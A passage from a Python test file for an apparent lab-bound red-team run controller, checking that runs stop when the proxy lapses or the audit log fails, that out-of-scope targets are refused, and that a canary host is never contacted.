    started = app_clock()
    code, folder = in_process(TRAFFIC)
    assert code == 1 and "ended: proxy_stopped" in capsys.readouterr().out
    requests = [entry["time"] for entry in app_requests(started)]
    print(f"last request {max(requests) - renewed[-1]:.2f} s after the last renewal")
    assert len(requests) > 5 and len(renewed) == last and max(requests) - renewed[-1] <= LIMIT_SECONDS
    assert lab_up.signer(folder) == "operator"


def test_a_log_that_cannot_be_written_ends_the_run(lab_up, in_process, monkeypatch, capsys):
    broken_at = []

    class Breaking(controller.AuditLog):
        def append(self, actor, event, **data):
            if self.chain.entries == 15 and not broken_at:
                broken_at.append(app_clock())
                os.close(self._file.fileno())
            super().append(actor, event, **data)

        def close(self):
            try:
                return super().close()
            except OSError:
                return self._chain
    monkeypatch.setattr(controller, "AuditLog", Breaking)
    started = app_clock()
    code, folder = in_process(TRAFFIC)
    assert code == 1 and "audit_failed" in capsys.readouterr().err
    logged = [entry for entry in lab_up.log(folder) if entry["event"] == "request"]
    requests = app_requests(started)
    # The request that could not be logged never left, nor did any after it.
    assert len(broken_at) == 1 and len(requests) == len(logged) == 12
    assert max(entry["time"] for entry in requests) <= broken_at[0]
    assert running("") == [] and not (folder / signing.SEAL_NAME).exists()


def test_a_target_outside_the_lab_is_refused_before_anything_starts(lab_up, capsys, monkeypatch):
    from red_totems.cli import main
    path = lab_up.manifest()
    content = json.loads(path.read_text(encoding="utf-8"))
    content["scope"]["allow"].append({"host": "example.com", "ports": [443]})
    path.write_text(json.dumps(content), encoding="utf-8")
    signing.signature_path(path).unlink()
    signing.sign_manifest(path, path.read_bytes(), signing.load_private(lab_up.folder / "approver.key"))
    monkeypatch.setenv("RED_TOTEMS_HOME", str(lab_up.home))
    runs = lab_up.folder / "never"
    assert main(["run", str(path), "--key", str(lab_up.folder / "operator.key"), "--runs", str(runs), "true"]) == 1
    assert "not_the_lab" in capsys.readouterr().err and not runs.exists()


def test_the_canary_was_never_reached(lab_up):
    """Last in this file: counts every run since the control."""
    assert lab.contacts("canary") == []
